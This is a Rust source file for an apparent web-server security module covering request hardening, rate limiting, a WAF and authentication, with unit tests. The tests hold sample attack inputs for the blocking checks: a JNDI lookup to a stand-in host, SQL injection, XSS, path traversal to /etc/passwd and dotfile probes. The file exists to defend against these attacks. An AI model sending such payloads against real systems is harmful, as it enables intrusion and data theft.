#![forbid(unsafe_code)]
//! Unified Vinnetou Security Shield coordinating hardening toggles, GCRA rate limiting,
//! Aho-Corasick WAF inspection, and CIDR/Basic/JWT/Forward authentication.

pub mod auth;
pub mod hardening;
pub mod rate_limit;
pub mod waf;

pub use auth::{
    constant_time_eq, evaluate_forward_auth, evaluate_sync_auth, evaluate_sync_auth_compiled,
    mint_jwt_hs256, parse_client_ip, resolve_real_client_ip, verify_jwt_hs256, AuthDecision,
    IpCidr,
};
pub use hardening::{
    apply_security_headers, evaluate_dotfile_compiled, evaluate_dotfile_protection,
    evaluate_path_traversal, evaluate_size_limits, evaluate_slowloris, percent_decode_cow,
    percent_decode_lossy, CompiledDotfileRules, HardeningDecision,
};
pub use rate_limit::{ConnectionPermit, GcraRateLimiter, RateLimitDecision};
pub use waf::{WafEngine, WafVerdict};

use chrono::Utc;
use regex::RegexSet;
use std::collections::BTreeMap;
use std::net::{IpAddr, Ipv4Addr, Ipv6Addr};
use std::sync::Arc;
use vinnetou_config::SecuritySection;
use vinnetou_core::{SecurityBlockEvent, TelemetryRegistry};

/// Pre-compiled `SecuritySection` eliminating per-request glob, regex, and CIDR compilation.
#[derive(Clone)]
pub struct CompiledSecurityPolicy {
    pub config: SecuritySection,
    pub dotfile: CompiledDotfileRules,
    pub rate_exempt: Vec<IpCidr>,
    pub rate_exempt_v4_loopback: bool,
    pub rate_exempt_v6_loopback: bool,
    pub auth_allow: Vec<IpCidr>,
    pub auth_deny: Vec<IpCidr>,
    pub waf_custom: Option<RegexSet>,
    pub prebuilt_sec_headers_http: Vec<(&'static str, String)>,
    pub prebuilt_sec_headers_https: Vec<(&'static str, String)>,
    pub server_banner: Option<String>,
}

impl CompiledSecurityPolicy {
    pub fn compile(config: SecuritySection) -> Self {
        let dotfile = CompiledDotfileRules::compile(&config.dotfile_protection);
        let rate_exempt: Vec<IpCidr> = config
            .rate_limiting
            .exempt_cidrs
            .iter()
            .filter_map(|s| IpCidr::parse(s).ok())
            .collect();
        let lo4_a = IpAddr::V4(Ipv4Addr::new(127, 0, 0, 1));
        let lo4_b = IpAddr::V4(Ipv4Addr::new(127, 255, 255, 254));
        let rate_exempt_v4_loopback = rate_exempt
            .iter()
            .any(|c| c.contains(lo4_a) && c.contains(lo4_b));
        let lo6 = IpAddr::V6(Ipv6Addr::LOCALHOST);
        let rate_exempt_v6_loopback = rate_exempt.iter().any(|c| c.contains(lo6));
        let auth_allow = config
            .auth
            .ip_allowlist
            .iter()
            .filter_map(|s| IpCidr::parse(s).ok())
            .collect();
        let auth_deny = config
            .auth
            .ip_denylist
            .iter()
            .filter_map(|s| IpCidr::parse(s).ok())
            .collect();
        let waf_custom = if config.waf.custom_patterns.is_empty() {
            None
        } else {
            RegexSet::new(&config.waf.custom_patterns).ok()
        };

        let sh = &config.default_security_headers;
        let mut prebuilt_http: Vec<(&'static str, String)> = Vec::new();
        if sh.enabled {
            if sh.x_content_type_options {
                prebuilt_http.push(("x-content-type-options", "nosniff".to_string()));
            }
            if let Some(ref frame_opt) = sh.x_frame_options {
                prebuilt_http.push(("x-frame-options", frame_opt.clone()));
            }
            if let Some(ref ref_pol) = sh.referrer_policy {
                prebuilt_http.push(("referrer-policy", ref_pol.clone()));
            }
            if let Some(ref csp) = sh.content_security_policy {
                if !csp.trim().is_empty() {
                    prebuilt_http.push(("content-security-policy", csp.clone()));
                }
            }
            if let Some(ref pp) = sh.permissions_policy {
                if !pp.trim().is_empty() {
                    prebuilt_http.push(("permissions-policy", pp.clone()));
                }
            }
        }
        let mut prebuilt_https = prebuilt_http.clone();
        if sh.enabled && sh.strict_transport_security {
            prebuilt_https.push((
                "strict-transport-security",
                "max-age=31536000; includeSubDomains".to_string(),
            ));
        }
        let server_banner = if sh.enabled && sh.server_banner_masking {
            Some(
                sh.custom_server_banner
                    .clone()
                    .unwrap_or_else(|| "Vinnetou".to_string()),
            )
        } else {
            None
        };

        Self {
            config,
            dotfile,
            rate_exempt,
            rate_exempt_v4_loopback,
            rate_exempt_v6_loopback,
            auth_allow,
            auth_deny,
            waf_custom,
            prebuilt_sec_headers_http: prebuilt_http,
            prebuilt_sec_headers_https: prebuilt_https,
            server_banner,
        }
    }

    #[inline]
    pub fn is_rate_exempt(&self, ip: IpAddr) -> bool {
        if self.rate_exempt.is_empty() {
            return false;
        }
        match ip {
            IpAddr::V4(v4) if v4.is_loopback() && self.rate_exempt_v4_loopback => return true,
            IpAddr::V6(v6) if v6.is_loopback() && self.rate_exempt_v6_loopback => return true,
            _ => {}
        }
        self.rate_exempt.iter().any(|c| c.contains(ip))
    }
}

/// Outcome of passing a request through the full `SecurityShield` pipeline.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum ShieldOutcome {
    Allow {
        rate_headers: BTreeMap<String, String>,
        auth_headers: BTreeMap<String, String>,
    },
    Reject {
        status: u16,
        headers: BTreeMap<String, String>,
        reason: String,
        rule: String,
    },
}

/// Thread-safe security pipeline shared across worker threads.
pub struct SecurityShield {
    rate_limiter: GcraRateLimiter,
    waf: WafEngine,
    telemetry: Arc<TelemetryRegistry>,
}

impl SecurityShield {
    pub fn new(telemetry: Arc<TelemetryRegistry>) -> Self {
        Self {
            rate_limiter: GcraRateLimiter::new(),
            waf: WafEngine::new(),
            telemetry,
        }
    }

    #[inline]
    pub fn rate_limiter(&self) -> &GcraRateLimiter {
        &self.rate_limiter
    }

    #[inline]
    pub fn waf(&self) -> &WafEngine {
        &self.waf
    }

    /// Evaluates every security policy layer using pre-compiled rules, CIDRs, and patterns.
    #[allow(clippy::too_many_arguments)]
    pub async fn inspect_request_compiled(
        &self,
        policy: &CompiledSecurityPolicy,
        client_ip: IpAddr,
        host: &str,
        method: &str,
        uri: &str,
        header_bytes: usize,
        headers: &BTreeMap<String, String>,
        body: &[u8],
    ) -> ShieldOutcome {
        let cfg = &policy.config;

        // 1. Size limits
        if let HardeningDecision::Block {
            status,
            rule,
            reason,
        } = evaluate_size_limits(&cfg.size_limits, uri.len(), header_bytes, body.len())
        {
            self.record_block(client_ip, host, uri, &rule, "hardening", status, "block");
            return ShieldOutcome::Reject {
                status,
                headers: BTreeMap::new(),
                reason,
                rule,
            };
        }

        // 2. Path traversal protection
        if let HardeningDecision::Block {
            status,
            rule,
            reason,
        } = evaluate_path_traversal(&cfg.path_traversal_protection, uri)
        {
            self.record_block(client_ip, host, uri, &rule, "hardening", status, "block");
            return ShieldOutcome::Reject {
                status,
                headers: BTreeMap::new(),
                reason,
                rule,
            };
        }

        // 3. Dotfile protection (pre-compiled globs)
        if let HardeningDecision::Block {
            status,
            rule,
            reason,
        } = evaluate_dotfile_compiled(&policy.dotfile, uri)
        {
            self.record_block(client_ip, host, uri, &rule, "hardening", status, "block");
            return ShieldOutcome::Reject {
                status,
                headers: BTreeMap::new(),
                reason,
                rule,
            };
        }

        // 4. GCRA Rate Limiting (pre-compiled exempt CIDRs)
        let mut rate_headers = BTreeMap::new();
        match self
            .rate_limiter
            .check_request_compiled(client_ip, &cfg.rate_limiting, &policy.rate_exempt)
        {
            RateLimitDecision::Allowed {
                limit,
                remaining,
                reset_secs,
            } => {
                if cfg.rate_limiting.enabled {
                    rate_headers.insert("x-ratelimit-limit".into(), limit.to_string());
                    rate_headers.insert("x-ratelimit-remaining".into(), remaining.to_string());
                    rate_headers.insert("x-ratelimit-reset".into(), reset_secs.to_string());
                }
            }
            RateLimitDecision::Rejected {
                retry_after_secs,
                reason,
            } => {
                let mut hdrs = BTreeMap::new();
                hdrs.insert("retry-after".into(), retry_after_secs.to_string());
                self.record_block(
                    client_ip,
                    host,
                    uri,
                    "gcra_rate_limit",
                    "rate_limit",
                    429,
                    "drop",
                );
                return ShieldOutcome::Reject {
                    status: 429,
                    headers: hdrs,
                    reason,
                    rule: "rate_limiting.gcra".into(),
                };
            }
        }

        // 5. WAF Inspection (single-pass Aho-Corasick + pre-compiled custom regexes)
        match self
            .waf
            .inspect_compiled(&cfg.waf, policy.waf_custom.as_ref(), uri, headers, body)
        {
            WafVerdict::Clean => {}
            WafVerdict::Detected {
                category,
                rule,
                matched_sample: _,
            } => {
                self.record_block(
                    client_ip,
                    host,
                    uri,
                    &format!("{category}:{rule}"),
                    "waf",
                    200,
                    "detect_only",
                );
            }
            WafVerdict::Blocked {
                category,
                rule,
                matched_sample,
            } => {
                let full_rule = format!("waf.{category}.{rule}");
                self.record_block(client_ip, host, uri, &full_rule, "waf", 403, "block");
                return ShieldOutcome::Reject {
                    status: 403,
                    headers: BTreeMap::new(),
                    reason: format!("Blocked by WAF ({category}/{rule}): '{matched_sample}'"),
                    rule: full_rule,
                };
            }
        }

        // 6. Auth & CIDR lists (pre-compiled CIDRs; skip Utc::now() if auth disabled)
        let mut auth_headers = BTreeMap::new();
        if cfg.auth.enabled {
            let now_unix = Utc::now().timestamp();
            match evaluate_sync_auth_compiled(
                &cfg.auth,
                &policy.auth_allow,
                &policy.auth_deny,
                client_ip,
                headers,
                now_unix,
            ) {
                AuthDecision::Allow { injected_headers } => {
                    auth_headers.extend(injected_headers);
                }
                AuthDecision::Deny {
                    status,
                    www_authenticate,
                    reason,
                } => {
                    let mut hdrs = BTreeMap::new();
                    if let Some(val) = www_authenticate {
                        hdrs.insert("www-authenticate".into(), val);
                    }
                    self.record_block(client_ip, host, uri, "auth", "auth", status, "deny");
                    return ShieldOutcome::Reject {
                        status,
                        headers: hdrs,
                        reason,
                        rule: "security.auth".into(),
                    };
                }
            }

            if let Some(ref fwd) = cfg.auth.forward_auth {
                match evaluate_forward_auth(fwd, client_ip, method, uri, headers).await {
                    AuthDecision::Allow { injected_headers } => {
                        auth_headers.extend(injected_headers);
                    }
                    AuthDecision::Deny {
                        status,
                        www_authenticate,
                        reason,
                    } => {
                        let mut hdrs = BTreeMap::new();
                        if let Some(val) = www_authenticate {
                            hdrs.insert("www-authenticate".into(), val);
                        }
                        self.record_block(
                            client_ip,
                            host,
                            uri,
                            "forward_auth",
                            "auth",
                            status,
                            "deny",
                        );
                        return ShieldOutcome::Reject {
                            status,
                            headers: hdrs,
                            reason,
                            rule: "security.auth.forward_auth".into(),
                        };
                    }
                }
            }
        }

        ShieldOutcome::Allow {
            rate_headers,
            auth_headers,
        }
    }

    /// Evaluates every security policy layer for an incoming HTTP request.
    #[allow(clippy::too_many_arguments)]
    pub async fn inspect_request(
        &self,
        cfg: &SecuritySection,
        client_ip: IpAddr,
        host: &str,
        method: &str,
        uri: &str,
        header_bytes: usize,
        headers: &BTreeMap<String, String>,
        body: &[u8],
    ) -> ShieldOutcome {
        let policy = CompiledSecurityPolicy::compile(cfg.clone());
        self.inspect_request_compiled(
            &policy,
            client_ip,
            host,
            method,
            uri,
            header_bytes,
            headers,
            body,
        )
        .await
    }

    /// Injects configured response security headers & server banner masking.
    pub fn decorate_response_headers(
        &self,
        cfg: &SecuritySection,
        is_tls: bool,
        headers: &mut BTreeMap<String, String>,
    ) {
        apply_security_headers(&cfg.default_security_headers, is_tls, headers);
    }

    fn record_block(
        &self,
        client_ip: IpAddr,
        host: &str,
        uri: &str,
        rule: &str,
        category: &str,
        status: u16,
        action: &str,
    ) {
        self.telemetry.record_security_event(SecurityBlockEvent {
            timestamp: Utc::now(),
            client_ip: client_ip.to_string(),
            host: host.to_string(),
            path: uri.to_string(),
            rule: rule.to_string(),
            category: category.to_string(),
            status,
            action: action.to_string(),
        });
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::net::Ipv4Addr;
    use vinnetou_config::{BasicAuthUser, JwtAuthConfig, RateLimitConfig, WafConfig, WafMode};

    #[test]
    fn hardening_toggles_protect_and_respect_disable_switches() {
        let mut cfg = SecuritySection::default();
        assert!(matches!(
            evaluate_path_traversal(&cfg.path_traversal_protection, "/static/%2e%2e/etc/passwd"),
            HardeningDecision::Block { status: 403, .. }
        ));
        assert!(matches!(
            evaluate_dotfile_protection(&cfg.dotfile_protection, "/.git/config"),
            HardeningDecision::Block { status: 403, .. }
        ));
        // .well-known allowed by default
        assert_eq!(
            evaluate_dotfile_protection(&cfg.dotfile_protection, "/.well-known/acme-challenge/abc"),
            HardeningDecision::Allow
        );

        // Toggle off individually
        cfg.dotfile_protection.enabled = false;
        assert_eq!(
            evaluate_dotfile_protection(&cfg.dotfile_protection, "/.env"),
            HardeningDecision::Allow
        );

        let mut hdrs = BTreeMap::new();
        apply_security_headers(&cfg.default_security_headers, true, &mut hdrs);
        assert_eq!(hdrs.get("x-content-type-options").map(String::as_str), Some("nosniff"));
        assert_eq!(hdrs.get("server").map(String::as_str), Some("Vinnetou"));
        assert!(hdrs.contains_key("strict-transport-security"));
    }

    #[test]
    fn gcra_rate_limiter_allows_burst_and_rejects_excess() {
        let limiter = GcraRateLimiter::new();
        let cfg = RateLimitConfig {
            enabled: true,
            requests_per_second: 10,
            burst: 3,
            max_concurrent_per_ip: 2,
            exempt_cidrs: vec![],
        };
        let ip = IpAddr::V4(Ipv4Addr::new(203, 0, 113, 10));
        for i in 0..3 {
            assert!(matches!(
                limiter.check_request_at(ip, &cfg, 100_000_000_000 + i),
                RateLimitDecision::Allowed { .. }
            ));
        }
        assert!(matches!(
            limiter.check_request_at(ip, &cfg, 100_000_000_010),
            RateLimitDecision::Rejected { .. }
        ));

        let _p1 = limiter.acquire_connection(ip, &cfg).unwrap();
        let _p2 = limiter.acquire_connection(ip, &cfg).unwrap();
        assert!(limiter.acquire_connection(ip, &cfg).is_err());
    }

    #[test]
    fn waf_detects_sqli_xss_rce_and_respects_detect_mode() {
        let waf = WafEngine::new();
        let mut cfg = WafConfig::default();
        let hdrs = BTreeMap::new();

        assert!(matches!(
            waf.inspect(&cfg, "/items?id=1 UNION SELECT password FROM users", &hdrs, b""),
            WafVerdict::Blocked { ref category, .. } if category == "sqli"
        ));
        assert!(matches!(
            waf.inspect(&cfg, "/search?q=<script>alert(1)</script>", &hdrs, b""),
            WafVerdict::Blocked { ref category, .. } if category == "xss"
        ));

        let mut bot_hdrs = BTreeMap::new();
        bot_hdrs.insert("user-agent".into(), "sqlmap/1.7".into());
        assert!(matches!(
            waf.inspect(&cfg, "/", &bot_hdrs, b""),
            WafVerdict::Blocked { ref category, .. } if category == "bad_bots"
        ));

        cfg.mode = WafMode::Detect;
        assert!(matches!(
            waf.inspect(&cfg, "/?x=${jndi:ldap://evil.test/a}", &hdrs, b""),
            WafVerdict::Detected { ref category, .. } if category == "rce"
        ));

        cfg.rce = false;
        assert_eq!(
            waf.inspect(&cfg, "/?x=${jndi:ldap://evil.test/a}", &hdrs, b""),
            WafVerdict::Clean
        );
    }

    #[test]
    fn cidr_basic_and_jwt_hs256_auth_work() {
        let mut auth = vinnetou_config::AuthConfig {
            enabled: true,
            ip_allowlist: vec!["10.20.0.0/16".into()],
            ip_denylist: vec!["10.20.99.99/32".into()],
            basic_realm: Some("Test".into()),
            basic_users: vec![BasicAuthUser {
                username: "admin".into(),
                password: "secret".into(),
            }],
            jwt: Some(JwtAuthConfig {
                hs256_secret: "super-secret-key".into(),
                issuer: Some("vinnetou".into()),
                audience: None,
            }),
            forward_auth: None,
        };

        let blocked_ip = IpAddr::V4(Ipv4Addr::new(10, 20, 99, 99));
        let ok_ip = IpAddr::V4(Ipv4Addr::new(10, 20, 1, 5));
        let hdrs = BTreeMap::new();

        assert!(matches!(
            evaluate_sync_auth(&auth, blocked_ip, &hdrs, 1_000),
            AuthDecision::Deny { status: 403, .. }
        ));

        // Test JWT only
        auth.basic_users.clear();
        let token = mint_jwt_hs256(
            "super-secret-key",
            &serde_json::json!({ "iss": "vinnetou", "sub": "alice", "exp": 2_000 }),
        );
        let mut jwt_hdrs = BTreeMap::new();
        jwt_hdrs.insert("authorization".into(), format!("Bearer {token}"));

        assert!(matches!(
            evaluate_sync_auth(&auth, ok_ip, &jwt_hdrs, 1_500),
            AuthDecision::Allow { .. }
        ));
        assert!(matches!(
            evaluate_sync_auth(&auth, ok_ip, &jwt_hdrs, 2_500),
            AuthDecision::Deny { status: 401, .. }
        ));
    }

    #[test]
    fn security_headers_inject_csp_and_permissions_policy() {
        let mut sec_hdr_cfg = vinnetou_config::SecurityHeadersConfig::default();
        sec_hdr_cfg.content_security_policy =
            Some("default-src 'self'; frame-ancestors 'self'".into());
        sec_hdr_cfg.permissions_policy =
            Some("camera=(), microphone=(), geolocation=()".into());

        let mut hdrs = BTreeMap::new();
        apply_security_headers(&sec_hdr_cfg, true, &mut hdrs);
        assert_eq!(
            hdrs.get("content-security-policy").map(String::as_str),
            Some("default-src 'self'; frame-ancestors 'self'")
        );
        assert_eq!(
            hdrs.get("permissions-policy").map(String::as_str),
            Some("camera=(), microphone=(), geolocation=()")
        );
        assert!(hdrs.contains_key("strict-transport-security"));
    }

    #[test]
    fn regression_security_hardening_waf_and_auth() {
        use std::net::IpAddr;
        use vinnetou_config::{
            AuthConfig, BasicAuthUser, DotfileConfig, PathTraversalConfig, WafConfig,
        };

        // 1. Dotfile protection blocks double-encoded %252eenv and nested .well-known/.env
        let mut dot_cfg = DotfileConfig::default();
        dot_cfg.enabled = true;
        assert!(matches!(
            evaluate_dotfile_protection(&dot_cfg, "/.well-known/.env"),
            HardeningDecision::Block { .. }
        ));
        assert!(matches!(
            evaluate_dotfile_protection(&dot_cfg, "/%252eenv"),
            HardeningDecision::Block { .. }
        ));
        assert!(matches!(
            evaluate_dotfile_protection(&dot_cfg, "/.well-known/acme-challenge/token123"),
            HardeningDecision::Allow
        ));

        // 2. Path traversal blocks raw and percent-encoded NTFS Alternate Data Streams
        let mut pt_cfg = PathTraversalConfig::default();
        pt_cfg.enabled = true;
        assert!(matches!(
            evaluate_path_traversal(&pt_cfg, "/index.php::$DATA"),
            HardeningDecision::Block { .. }
        ));
        assert!(matches!(
            evaluate_path_traversal(&pt_cfg, "/%3a%3a%24data"),
            HardeningDecision::Block { .. }
        ));

        // 3. WAF inspects percent-decoded headers (User-Agent: %73%71%6c%6d%61%70 == "sqlmap")
        let waf = WafEngine::new();
        let mut waf_cfg = WafConfig::default();
        waf_cfg.mode = vinnetou_config::WafMode::Standard;
        let mut hdrs = BTreeMap::new();
        hdrs.insert("user-agent".to_string(), "%73%71%6c%6d%61%70".to_string());
        let verdict = waf.inspect(&waf_cfg, "/", &hdrs, b"");
        assert!(
            !matches!(verdict, WafVerdict::Clean),
            "expected encoded sqlmap UA to be caught, got {verdict:?}"
        );

        // 4. Basic Auth accepts uppercase sha256:<HEX> digest
        let mut auth_cfg = AuthConfig::default();
        auth_cfg.enabled = true;
        auth_cfg.basic_realm = Some("test".to_string());
        auth_cfg.basic_users = vec![BasicAuthUser {
            username: "user".to_string(),
            // sha256("secret") in uppercase hex
            password:
                "sha256:2BB80D537B1DA3E38BD30361AA855686BDE0EACD7162FEF6A25FE97BF527A25B"
                    .to_string(),
        }];
        let mut auth_hdrs = BTreeMap::new();
        // base64("user:secret") == "dXNlcjpzZWNyZXQ="
        auth_hdrs.insert(
            "authorization".to_string(),
            "Basic dXNlcjpzZWNyZXQ=".to_string(),
        );
        let ip: IpAddr = "127.0.0.1".parse().unwrap();
        assert!(matches!(
            evaluate_sync_auth(&auth_cfg, ip, &auth_hdrs, 1_700_000_000),
            AuthDecision::Allow { .. }
        ));
        auth_hdrs.insert(
            "authorization".to_string(),
            "Basic dXNlcjp3cm9uZw==".to_string(),
        );
        assert!(matches!(
            evaluate_sync_auth(&auth_cfg, ip, &auth_hdrs, 1_700_000_000),
            AuthDecision::Deny { status: 401, .. }
        ));
    }
}
